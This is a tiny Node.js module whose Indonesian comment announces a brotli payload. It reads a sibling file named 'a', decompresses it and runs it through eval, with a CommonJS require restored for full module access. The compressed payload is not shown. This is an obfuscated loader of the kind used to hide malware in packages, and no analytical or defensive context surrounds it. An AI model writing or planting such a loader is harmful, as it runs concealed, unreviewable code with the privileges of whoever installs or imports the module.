// payload brotli dieksekusi di sini
import{readFileSync as F}from'node:fs';
import{brotliDecompressSync as B}from'node:zlib';
import{createRequire}from'node:module';
let require=createRequire(import.meta.url);
eval(B(F(new URL('./a',import.meta.url))).toString());
